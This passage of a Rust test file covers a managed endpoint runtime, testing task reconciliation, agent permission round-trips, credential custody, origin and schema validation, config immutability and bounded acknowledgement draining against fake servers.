        .await
        .unwrap()
        .unwrap();
    assert_eq!(
        starts.load(std::sync::atomic::Ordering::SeqCst),
        usize::from(!intent_failure)
    );
    assert_eq!(
        attempts.load(std::sync::atomic::Ordering::SeqCst),
        usize::from(launched)
    );
    assert!(!marker.exists());
    assert_eq!(
        hooks
            .outcome_write
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        write_failures
    );
    assert_eq!(
        hooks
            .intent_write
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        usize::from(intent_failure)
    );
    let record = load_record(dir.path(), &task.task_id).unwrap().unwrap();
    assert!(matches!(record.state.as_str(), "resolved" | "uploaded"));
    let outcome = record.outcome.unwrap();
    assert_eq!(
        outcome.state,
        if launched {
            ManagedTaskOutcomeState::Unknown
        } else {
            ManagedTaskOutcomeState::Failed
        }
    );
    assert_eq!(
        outcome.error_code.as_deref(),
        Some(if launched {
            "managed_execution_unknown"
        } else if intent_failure {
            "managed_journal_write_failed"
        } else {
            "managed_start_denied"
        })
    );
}

#[tokio::test]
async fn managed_reconciliation_preserves_unstarted_failure() {
    assert_reconciled_failure(false, 0, false).await;
}

#[tokio::test]
async fn managed_reconciliation_retries_unstarted_settlement_before_stop() {
    assert_reconciled_failure(false, 1, false).await;
}

#[tokio::test]
async fn managed_reconciliation_retries_launched_panic_without_replay() {
    assert_reconciled_failure(true, 1, false).await;
}

#[tokio::test]
async fn managed_reconciliation_records_unaccepted_failure_without_starting() {
    assert_reconciled_failure(false, 0, true).await;
}

#[tokio::test]
async fn managed_agent_execution_permission_and_ack() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    config.workspaces = vec![ManagedWorkspaceSpec {
        workspace_id: "repo.main".to_string(),
        label: "Main checkout".to_string(),
        path: dir.path().to_string_lossy().to_string(),
        hint: None,
    }];

    let permission_request = Arc::new(Mutex::new(Option::<Value>::None));
    let permission_h = permission_request.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let mut agent_assignment = assignment(json!({"prompt": "do work"}));
    agent_assignment.capability_id = "cap.agent".to_string();
    agent_assignment.workspace_id = Some("repo.main".to_string());
    let assignment_json = serde_json::to_value(agent_assignment).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                *polls_h.lock().unwrap() += 1;
                let n = *polls_h.lock().unwrap();
                let assignments = if n == 1 {
                    vec![assignment_json.clone()]
                } else {
                    vec![]
                };
                // Deliver the resolution only after the device uploaded its
                // prompt; keep repeating until acknowledged.
                let permission_id = permission_h
                    .lock()
                    .unwrap()
                    .as_ref()
                    .and_then(|p| p["permissionId"].as_str().map(str::to_string));
                let acknowledged: Vec<String> = body["acknowledgedPermissionIds"]
                    .as_array()
                    .map(|a| {
                        a.iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                let resolutions = match permission_id {
                    Some(id) if !acknowledged.contains(&id) => vec![json!({
                        "permissionId": id,
                        "taskId": "task_00000000000000000001",
                        "leaseId": "lease_00000000000000000001",
                        "leaseSeq": 1,
                        "resolution": {"selectedOptionId": "allow"},
                    })],
                    _ => vec![],
                };
                (
                    200,
                    poll_body(json!(assignments), json!([]), json!(resolutions)),
                )
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/permission" => {
                *permission_h.lock().unwrap() = Some(body.clone());
                (200, pending_permission_reply(body))
            }
            "/api/endpoints/worker/complete" => {
                completed_h.lock().unwrap().push(body.clone());
                (200, ack_view(body, "cap.agent"))
            }
            _ => (404, json!({"ok": false})),
        }
    }));
    config.server_origin = server.origin.clone();

    let cwd_seen = Arc::new(Mutex::new(None::<PathBuf>));
    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: Arc::new(Mutex::new(None)),
        cwd_seen: cwd_seen.clone(),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "end_turn",
        cleanup_complete: true,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            let _ = handle.await;
        })
        .await;

    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
    assert_eq!(
        outcomes[0]["result"]["stdout"]["preview"],
        json!("agent-finished:allow")
    );
    // The referenced workspace resolves to the real declared device path —
    // the member-facing identifier never reaches the executor.
    assert_eq!(*cwd_seen.lock().unwrap(), Some(dir.path().to_path_buf()));
    // The resolution was delivered repeatedly until durably acknowledged.
    let poll_bodies = server.hits("/api/endpoints/worker/poll");
    assert!(poll_bodies.iter().any(|b| b["acknowledgedPermissionIds"]
        .as_array()
        .map(|a| !a.is_empty())
        .unwrap_or(false)));
    let record = load_record(dir.path(), "task_00000000000000000001")
        .unwrap()
        .unwrap();
    assert_eq!(record.resolved_permissions.len(), 1);
    assert_eq!(record.permission_prompts.len(), 1);
}

#[test]
fn managed_two_runtime_lock_contenders() {
    let dir = tempfile::tempdir().unwrap();
    let lock_dir = managed_dir(dir.path());
    let first = KernelFileLock::try_acquire(&lock_dir, "runtime.owner.lock").unwrap();
    assert!(first.is_some());
    let second = KernelFileLock::try_acquire(&lock_dir, "runtime.owner.lock").unwrap();
    assert!(second.is_none(), "a second owner must not acquire the lock");
    drop(first);
    let third = KernelFileLock::try_acquire(&lock_dir, "runtime.owner.lock").unwrap();
    assert!(third.is_some());
}

#[test]
fn managed_separate_custody_refs_across_roots() {
    let dir_a = tempfile::tempdir().unwrap();
    let dir_b = tempfile::tempdir().unwrap();
    let mk = |dir: &std::path::Path| {
        let custody = crate::custody::select_custody_adapter(CustodyOptions {
            preference: CustodyPreference::File,
            file: Some(FileCustodyConfig {
                data_dir: managed_dir(dir),
                wrap_secret: rand::random(),
            }),
        })
        .unwrap();
        let mut config = config_at(dir, "");
        config.credential_ref = None;
        set_server_origin(&mut config, "https://meshrix.example.org").unwrap();
        (custody, config)
    };
    let (custody_a, config_a) = mk(dir_a.path());
    let (custody_b, config_b) = mk(dir_b.path());
    assert_ne!(config_a.credential_ref, config_b.credential_ref);
    let cred_a = device_credential(&config_a, custody_a.as_ref()).unwrap();
    let cred_b = device_credential(&config_b, custody_b.as_ref()).unwrap();
    assert!(device_credential_ok(&cred_a));
    assert!(device_credential_ok(&cred_b));
    // Independent roots never share credential material.
    assert_ne!(cred_a, cred_b);
    // The winner is stable: a second load returns the bound credential.
    assert_eq!(
        device_credential(&config_a, custody_a.as_ref()).unwrap(),
        cred_a
    );
}

#[test]
fn managed_origin_policy_enforced() {
    assert!(validate_origin("https://meshrix.example.org", false).is_ok());
    for bad in [
        "https://user:pw@meshrix.example.org",
        "https://meshrix.example.org/path",
        "https://meshrix.example.org?q=1",
        "https://meshrix.example.org#f",
        "http://10.0.0.5:8443",
        "ftp://meshrix.example.org",
    ] {
        assert!(
            validate_origin(bad, false).is_err(),
            "expected rejection: {bad}"
        );
    }
    // Loopback HTTP only as literal IP and only behind the flag.
    assert!(validate_origin("http://127.0.0.1:8443", false).is_err());
    assert!(validate_origin("http://localhost:8443", true).is_err());
    assert!(validate_origin("http://127.0.0.1:8443", true).is_ok());
    assert!(validate_origin("http://[::1]:8443", true).is_ok());
}

#[test]
fn account_portal_uses_configured_origin_except_for_hosted_split() {
    let mut config = ManagedConfig {
        server_origin: "https://device.example.org:8443/".into(),
        ..Default::default()
    };
    assert_eq!(
        config.account_portal_url("ABCD-EFGH").unwrap(),
        "https://device.example.org:8443/account#entry=ABCD-EFGH"
    );

    config.server_origin = super::config::DEFAULT_HOSTED_SERVER_ORIGIN.into();
    assert_eq!(
        config.account_portal_url("ABCD-EFGH").unwrap(),
        "https://account.meshrix.io/account#entry=ABCD-EFGH"
    );
}

#[test]
fn managed_closed_schema_validation() {
    use super::schema::compile_managed_schema;
    let compiled = compile_managed_schema(&json!({
        "type": "object",
        "required": ["name"],
        "properties": {
            "name": { "type": "string" },
            "count": { "type": "integer", "minimum": 1 },
            "nested": {
                "type": "object",
                "properties": { "flag": { "type": "boolean" } },
            },
            "choice": { "enum": ["a", "b"] },
        },
        "additionalProperties": false,
    }))
    .unwrap();
    assert!(compiled
        .is_valid(&json!({"name": "x", "count": 2, "nested": {"flag": true}, "choice": "a"})));
    assert!(!compiled.is_valid(&json!({"name": 1})));
    assert!(!compiled.is_valid(&json!({"name": "x", "extra": 1})));
    assert!(!compiled.is_valid(&json!({"name": "x", "choice": "z"})));
    assert!(!compiled.is_valid(&json!({"name": "x", "nested": {"flag": 1}})));

    for bad in [
        json!({"type": "object", "$ref": "https://evil/schema"}),
        json!({"type": "object", "properties": {"x": {"type": "weird"}}}),
        json!({"type": "object", "patternProperties": {"a": {}}}),
        json!({"type": "string", "properties": {"a": {}}}),
        json!({"type": "object", "properties": {"a": true}}),
        json!({"type": "object", "required": ["missing"], "properties": {"a": {}} }),
        json!({"type": "string", "minLength": 5, "maxLength": 2}),
        json!({"type": "array", "uniqueItems": "yes"}),
        json!({"type": "object", "minLength": 1, "maxItems": 2}),
        json!({"type": ["object", "object"]}),
        json!({"enum": []}),
        json!({"enum": ["a", "a"]}),
        json!(false),
    ] {
        assert!(
            compile_managed_schema(&bad).is_err(),
            "expected schema rejection"
        );
    }

    // Declared unions are supported; wrong-kind input still fails.
    let union = compile_managed_schema(&json!({
        "type": ["string", "integer"], "minimum": 0,
    }))
    .unwrap();
    assert!(union.is_valid(&json!("x")) || union.is_valid(&json!(3)));
    assert!(!union.is_valid(&json!(true)));

    // Type inference from typed keywords behaves like the server: object
    // keywords imply an object; a plain string then fails.
    let inferred = compile_managed_schema(&json!({
        "properties": { "a": { "type": "string" } },
        "additionalProperties": false,
    }))
    .unwrap();
    assert!(inferred.is_valid(&json!({"a": "x"})));
    assert!(!inferred.is_valid(&json!("nope")));
    // Incompatible inferred groups are rejected.
    assert!(compile_managed_schema(&json!({"minLength": 1, "minItems": 1})).is_err());

    // uniqueItems: only arrays accept it, booleans only.
    assert!(compile_managed_schema(&json!({"type": "array", "uniqueItems": true})).is_ok());
    let unique = compile_managed_schema(&json!({"type": "array", "uniqueItems": true})).unwrap();
    assert!(!unique.is_valid(&json!([1, 1])));
    assert!(unique.is_valid(&json!([1, 2])));

    // additionalProperties is the only boolean-node position; nested
    // required inherits parent properties inside combinators.
    assert!(compile_managed_schema(&json!({
        "type": "object",
        "properties": { "a": { "type": "string" } },
        "allOf": [{ "type": "object", "required": ["a"] }],
    }))
    .is_ok());
}

#[test]
fn managed_config_and_journal_rules() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    set_server_origin(&mut config, "https://meshrix.example.org").unwrap();
    save_managed_config(dir.path(), &config).unwrap();
    assert!(load_managed_config(dir.path()).unwrap().is_some());
    // Origin is immutable once configured.
    assert!(set_server_origin(&mut config, "https://other.example.org").is_err());
    assert!(set_server_origin(&mut config, "https://meshrix.example.org").is_ok());

    // Full immutable identity comparison on accept.
    let record = accept(dir.path(), &assignment(json!({"a":1}))).unwrap();
    assert_eq!(restart_state(&record), ManagedTaskOutcomeState::Unknown);
    assert_eq!(
        accept(dir.path(), &assignment(json!({"a":1}))).unwrap(),
        record
    );
    let mut changed = assignment(json!({"a":1}));
    changed.input = json!({"a":2});
    assert!(accept(dir.path(), &changed).is_err());
    let mut stale_lease = assignment(json!({"a":1}));
    stale_lease.lease_seq = 9;
    assert!(accept(dir.path(), &stale_lease).is_err());

    // Outcome idempotence and conflict detection.
    mark_launched(dir.path(), "task_00000000000000000001").unwrap();
    let outcome = ManagedTaskOutcome {
        task_id: "task_00000000000000000001".to_string(),
        lease_id: "lease_00000000000000000001".to_string(),
        lease_seq: 1,
        state: ManagedTaskOutcomeState::Succeeded,
        result: json!({"ok": true}),
        error_code: None,
    };
    record_outcome(dir.path(), "task_00000000000000000001", outcome.clone()).unwrap();
    record_outcome(dir.path(), "task_00000000000000000001", outcome.clone()).unwrap();
    let mut conflict = outcome.clone();
    conflict.error_code = Some("x".to_string());
    assert!(record_outcome(dir.path(), "task_00000000000000000001", conflict).is_err());
    assert_eq!(pending_uploads(dir.path()).unwrap().len(), 1);

    // Credential material never appears in serialized protocol views.
    let endpoint_json = serde_json::to_string(&ManagedEndpoint {
        endpoint_id: "e".to_string(),
        tenant_id: "t".to_string(),
        organization_id: "o".to_string(),
        label: "l".to_string(),
        kind: ManagedEndpointKind::Workstation,
        state: ManagedEndpointState::Active,
        generation: 1,
        allowed_capability_ids: vec![],
        published_capabilities: vec![],
        published_workspaces: vec![],
    })
    .unwrap();
    assert!(!endpoint_json.contains("credential"));

    // Configuration bound checks fail closed at save.
    let mut bad = config_at(dir.path(), "https://meshrix.example.org");
    bad.concurrency = Some(9);
    assert!(save_managed_config(dir.path(), &bad).is_err());
    let mut bad = config_at(dir.path(), "https://meshrix.example.org");
    bad.heartbeat_ms = Some(0);
    assert!(save_managed_config(dir.path(), &bad).is_err());
    let mut bad = config_at(dir.path(), "https://meshrix.example.org");
    bad.commands = vec![command_spec("cat")];
    bad.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.child".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "dup".to_string(),
        revision: 1,
        enabled: true,
    }];
    assert!(save_managed_config(dir.path(), &bad).is_err());
    let mut bad = config_at(dir.path(), "https://meshrix.example.org");
    let mut rel = command_spec("cat");
    rel.executable = "echo".to_string();
    bad.commands = vec![rel];
    assert!(save_managed_config(dir.path(), &bad).is_err());
}

#[test]
fn managed_wire_closed_schemas() {
    let assignment = assignment(json!({}));
    let json = serde_json::to_string(&assignment).unwrap();
    let parsed: ManagedTaskAssignment = serde_json::from_str(&json).unwrap();
    assert_eq!(parsed, assignment);
    assert!(parsed.protocol_ok());

    let mut foreign = serde_json::to_value(&assignment).unwrap();
    foreign
        .as_object_mut()
        .unwrap()
        .insert("surprise".to_string(), json!(1));
    assert!(serde_json::from_value::<ManagedTaskAssignment>(foreign).is_err());

    let start: ManagedStartResponse = serde_json::from_value(json!({
        "taskId": "t", "leaseId": "l", "leaseSeq": 1,
        "authorized": true, "cancelRequested": false,
    }))
    .unwrap();
    assert!(start.authorized && !start.cancel_requested);

    assert!(device_credential_ok("mdc_0123456789abcdef0123456789abcdef"));
    assert!(!device_credential_ok(
        "met_0123456789abcdef0123456789abcdef"
    ));
    assert!(enrollment_token_ok("met_0123456789abcdef0123456789abcdef"));
    assert!(!device_credential_ok("mdc_short"));
}

#[test]
fn managed_config_initial_enrollment_commits_without_rebinding() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.endpoint_id = None;
    config.organization_id = None;
    config.tenant_id = None;
    config.credential_ref = None;
    save_managed_config(dir.path(), &config).unwrap();
    set_server_origin(&mut config, "https://meshrix.example.org").unwrap();
    save_managed_config(dir.path(), &config).unwrap();
    config.endpoint_id = Some("end_0000000001".to_string());
    config.organization_id = Some("org_0000000001".to_string());
    config.tenant_id = Some("ten_0000000001".to_string());
    save_managed_config(dir.path(), &config).unwrap();
    assert_eq!(
        load_managed_config(dir.path()).unwrap(),
        Some(config.clone())
    );
    save_managed_config(dir.path(), &config).unwrap();

    let path = managed_dir(dir.path()).join("managed.config.json");
    let committed = std::fs::read(&path).unwrap();
    let mut changed = config.clone();
    changed.server_origin = "https://other.example.org".to_string();
    let mut changed_ref = config.clone();
    changed_ref.credential_ref = Some("meshrix.managed-endpoint.credential.other".to_string());
    let mut changed_device = config.clone();
    changed_device.endpoint_id = Some("end_0000000002".to_string());
    let mut changed_org = config.clone();
    changed_org.organization_id = Some("org_0000000002".to_string());
    let mut changed_tenant = config.clone();
    changed_tenant.tenant_id = Some("ten_0000000002".to_string());
    let mut unbound = config.clone();
    unbound.endpoint_id = None;
    unbound.organization_id = None;
    unbound.tenant_id = None;
    for replacement in [
        changed,
        changed_ref,
        changed_device,
        changed_org,
        changed_tenant,
        unbound,
    ] {
        assert_eq!(
            save_managed_config(dir.path(), &replacement)
                .unwrap_err()
                .code,
            "managed_config_immutable"
        );
        assert_eq!(std::fs::read(&path).unwrap(), committed);
    }
}

#[test]
fn managed_config_corrupt_existing_is_preserved() {
    let dir = tempfile::tempdir().unwrap();
    let config = config_at(dir.path(), "https://meshrix.example.org");
    save_managed_config(dir.path(), &config).unwrap();
    let path = managed_dir(dir.path()).join("managed.config.json");
    let invalid = b"{invalid configuration";
    std::fs::write(&path, invalid).unwrap();
    assert_eq!(
        save_managed_config(dir.path(), &config).unwrap_err().code,
        "managed_config_invalid"
    );
    assert_eq!(std::fs::read(&path).unwrap(), invalid);
}

#[test]
fn managed_config_runtime_requires_enrollment() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "http://127.0.0.1:9");
    config.endpoint_id = None;
    config.organization_id = None;
    config.tenant_id = None;
    assert!(matches!(
        ManagedRuntime::new_development(
            dir.path(),
            config,
            "mdc_0123456789abcdef0123456789abcdef",
        ),
        Err(error) if error.code == "managed_not_enrolled"
    ));
}

#[test]
fn managed_config_rejects_nul_executable() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "https://meshrix.example.org");
    let mut command = command_spec("cat");
    command.executable.push('\0');
    config.commands.push(command);
    assert_eq!(
        save_managed_config(dir.path(), &config).unwrap_err().code,
        "managed_config_invalid"
    );
}

#[test]
fn managed_only_enabled_capabilities_publish() {
    let mut config = config_at(
        std::path::Path::new("/unused"),
        "https://meshrix.example.org",
    );
    let mut enabled = command_spec("cat");
    enabled.enabled = true;
    let mut disabled = command_spec("cat");
    disabled.capability_id = "cap.hidden".to_string();
    disabled.enabled = false;
    config.commands = vec![enabled, disabled];
    config.agent_profiles = vec![
        ManagedAgentSpec {
            capability_id: "cap.agent".to_string(),
            profile_id: "profile.fake".to_string(),
            label: "A".to_string(),
            revision: 3,
            enabled: true,
        },
        ManagedAgentSpec {
            capability_id: "cap.agent.off".to_string(),
            profile_id: "profile.other".to_string(),
            label: "B".to_string(),
            revision: 1,
            enabled: false,
        },
    ];
    let capabilities = published_capabilities(&config);
    assert_eq!(capabilities.len(), 2);
    let ids: Vec<&str> = capabilities
        .iter()
        .map(|c| c.capability_id.as_str())
        .collect();
    assert!(ids.contains(&"cap.child"));
    assert!(ids.contains(&"cap.agent"));
    let agent = capabilities
        .iter()
        .find(|c| c.capability_id == "cap.agent")
        .unwrap();
    assert_eq!(agent.kind, ManagedCapabilityKind::Agent);
    assert_eq!(agent.revision, 3);
    // The published schema is the closed agent input contract.
    assert_eq!(agent.input_schema["required"], json!(["prompt"]));
}

/* ------------------ required production-run fault cases ------------------ */

/// Restart with `pending-acks.json`: 300 queued acknowledgement ids drain
/// as one bounded 256 batch plus 44, and a restarted runtime never re-sends
/// acknowledged ids or completed history.
#[tokio::test]
async fn managed_pending_acks_drain_bounded_across_restart() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    let journal_dir = managed_dir(dir.path()).join("journal");
    std::fs::create_dir_all(&journal_dir).unwrap();
    let ids: Vec<String> = (0..300).map(|i| format!("mperm_{i:032x}")).collect();
    crate::private_fs::private_write_atomic(
        &journal_dir.join("pending-acks.json"),
        serde_json::to_string(&ids).unwrap().as_bytes(),
    )
    .unwrap();

    let acked = Arc::new(Mutex::new(Vec::<Vec<String>>::new()));
    let acked_h = acked.clone();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let sent: Vec<String> = body["acknowledgedPermissionIds"]
                .as_array()
                .map(|a| {
                    a.iter()
                        .filter_map(|v| v.as_str().map(str::to_string))
                        .collect()
                })
                .unwrap_or_default();
            if !sent.is_empty() {
                acked_h.lock().unwrap().push(sent);
            }
            (200, poll_body(json!([]), json!([]), json!([])))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    {
        let runtime = runtime(dir.path(), &config);
        let stop = runtime.stop_handle();
        let local = tokio::task::LocalSet::new();
        local
            .run_until(async {
                let handle = tokio::task::spawn_local(async move { runtime.run().await });
                for _ in 0..400 {
                    let remaining = std::fs::read_to_string(journal_dir.join("pending-acks.json"))
                        .map(|raw| serde_json::from_str::<Vec<String>>(&raw).unwrap().len())
                        .unwrap_or(usize::MAX);
                    if remaining == 0 {
                        break;
                    }
                    tokio::time::sleep(std::time::Duration::from_millis(10)).await;
                }
                stop.store(true, std::sync::atomic::Ordering::SeqCst);
                handle.await.unwrap().unwrap();
            })
            .await;
    }
    let batches = acked.lock().unwrap().clone();
    assert_eq!(batches.len(), 2);
    assert_eq!(batches[0].len(), 256);
    assert_eq!(batches[1].len(), 44);
    let mut all: Vec<String> = batches.into_iter().flatten().collect();
    all.sort();
    all.dedup();
    assert_eq!(all.len(), 300);

    // Restart: the drained queue is not re-acked and no completed history
    // is polled again.
    {
        let runtime = runtime(dir.path(), &config);
        let stop = runtime.stop_handle();
        let local = tokio::task::LocalSet::new();
        local
            .run_until(async {
                let handle = tokio::task::spawn_local(async move { runtime.run().await });
                tokio::time::sleep(std::time::Duration::from_millis(120)).await;
                stop.store(true, std::sync::atomic::Ordering::SeqCst);
                handle.await.unwrap().unwrap();
            })
            .await;
    }
    assert_eq!(acked.lock().unwrap().len(), 2);
}

/// A failure between the resolution write and the pending-ACK write is
/// repaired by exact redelivery — the historical resolution is untouched.
#[test]
fn managed_permission_resolution_redelivery_repairs_ack() {
    let dir = tempfile::tempdir().unwrap();
    let a = assignment(json!({"x": 1}));
    super::journal::accept(dir.path(), &a).unwrap();
    let pid = "mperm_abc";
    super::journal::persist_permission_prompt(
        dir.path(),
        &a.task_id,
        pid,
        &json!({"options": [{"optionId": "allow"}]}),
    )
    .unwrap();
    let resolution = json!({"selectedOptionId": "allow"});
    super::journal::record_permission_resolution(dir.path(), &a.task_id, pid, &resolution).unwrap();
    // Simulate the crash between the two writes.
    std::fs::remove_file(managed_dir(dir.path()).join("journal/pending-acks.json")).unwrap();
    // Exact redelivery repairs the ACK queue without rewriting history.
    super::journal::record_permission_resolution(dir.path(), &a.task_id, pid, &resolution).unwrap();
    let batch = super::journal::pending_ack_batch(dir.path()).unwrap();
    assert_eq!(batch, vec![pid.to_string()]);
    // A conflicting redelivery fails closed.
    assert!(super::journal::record_permission_resolution(
        dir.path(),
        &a.task_id,
        pid,
        &json!({"selectedOptionId": "deny"})
    )
    .is_err());
}

/// A resolution landing durably while the permission HTTP reply is held
/// fulfils the registered waiter — the held reply never strands it.
#[tokio::test]
async fn managed_early_permission_resolution_while_http_held() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    let permission_request = Arc::new(Mutex::new(Option::<Value>::None));
    let release = Arc::new((Mutex::new(false), std::sync::Condvar::new()));
    let permission_h = permission_request.clone();
    let release_h = release.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let mut a = assignment(json!({"prompt": "do work"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                *polls_h.lock().unwrap() += 1;
                let n = *polls_h.lock().unwrap();
                let assignments = if n == 1 {
                    vec![assignment_json.clone()]
                } else {
                    vec![]
                };
                let permission_id = permission_h
                    .lock()
                    .unwrap()
                    .as_ref()
                    .and_then(|p| p["permissionId"].as_str().map(str::to_string));
                let acknowledged: Vec<String> = body["acknowledgedPermissionIds"]
                    .as_array()
                    .map(|a| {
                        a.iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                let resolutions = match permission_id {
                    Some(id) if !acknowledged.contains(&id) => vec![json!({
                        "permissionId": id,
                        "taskId": "task_00000000000000000001",
                        "leaseId": "lease_00000000000000000001",
                        "leaseSeq": 1,
                        "resolution": {"selectedOptionId": "allow"},
                    })],
                    _ => vec![],
                };
                (
                    200,
                    poll_body(json!(assignments), json!([]), json!(resolutions)),
                )
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/permission" => {
                *permission_h.lock().unwrap() = Some(body.clone());
                // Hold the HTTP reply until the test releases it — the
                // waiter must resolve without this response.
                let (lock, cond) = &*release_h;
                let mut released = lock.lock().unwrap();
                while !*released {
                    released = cond.wait(released).unwrap();
                }
                (200, pending_permission_reply(body))
            }
            "/api/endpoints/worker/complete" => {
                completed_h.lock().unwrap().push(body.clone());
                (200, ack_view(body, "cap.agent"))
            }
            _ => (404, json!({"ok": false})),
        }
    }));
    let guard = ReleaseFixtureReply(release.clone());
    config.server_origin = server.origin.clone();

    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: Arc::new(Mutex::new(None)),
        cwd_seen: Arc::new(Mutex::new(None)),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "end_turn",
        cleanup_complete: true,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            {
                let outcomes = completed.lock().unwrap();
                assert_eq!(outcomes.len(), 1);
                assert_eq!(outcomes[0]["state"], json!("succeeded"));
                assert_eq!(
                    outcomes[0]["result"]["stdout"]["preview"],
                    json!("agent-finished:allow")
                );
            }
            drop(guard);
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;

    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes.len(), 1);
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
    assert_eq!(
        outcomes[0]["result"]["stdout"]["preview"],
        json!("agent-finished:allow")
    );
}

/// A transient permission-request failure retries the SAME stable
/// permission id — never a new id, never user cancellation.
#[tokio::test]
async fn managed_transient_permission_request_retries_same_id() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    let permission_hits = Arc::new(Mutex::new(Vec::<Value>::new()));
    let permission_h = permission_hits.clone();
    let resolved_once = Arc::new(Mutex::new(false));
    let resolved_h = resolved_once.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let mut a = assignment(json!({"prompt": "do work"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                *polls_h.lock().unwrap() += 1;
                let n = *polls_h.lock().unwrap();
                let assignments = if n == 1 {
                    vec![assignment_json.clone()]
                } else {
                    vec![]
                };
                let permission_id = permission_h
                    .lock()
                    .unwrap()
                    .first()
                    .and_then(|p| p["permissionId"].as_str().map(str::to_string));
                let acknowledged: Vec<String> = body["acknowledgedPermissionIds"]
                    .as_array()
                    .map(|a| {
                        a.iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                let resolutions = match (permission_id, *resolved_h.lock().unwrap()) {
                    (Some(id), true) if !acknowledged.contains(&id) => vec![json!({
                        "permissionId": id,
                        "taskId": "task_00000000000000000001",
                        "leaseId": "lease_00000000000000000001",
                        "leaseSeq": 1,
                        "resolution": {"selectedOptionId": "allow"},
                    })],
                    _ => vec![],
                };
                (
                    200,
                    poll_body(json!(assignments), json!([]), json!(resolutions)),
                )
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/permission" => {
                permission_h.lock().unwrap().push(body.clone());
                if permission_h.lock().unwrap().len() == 1 {
                    // Transient failure on the first attempt.
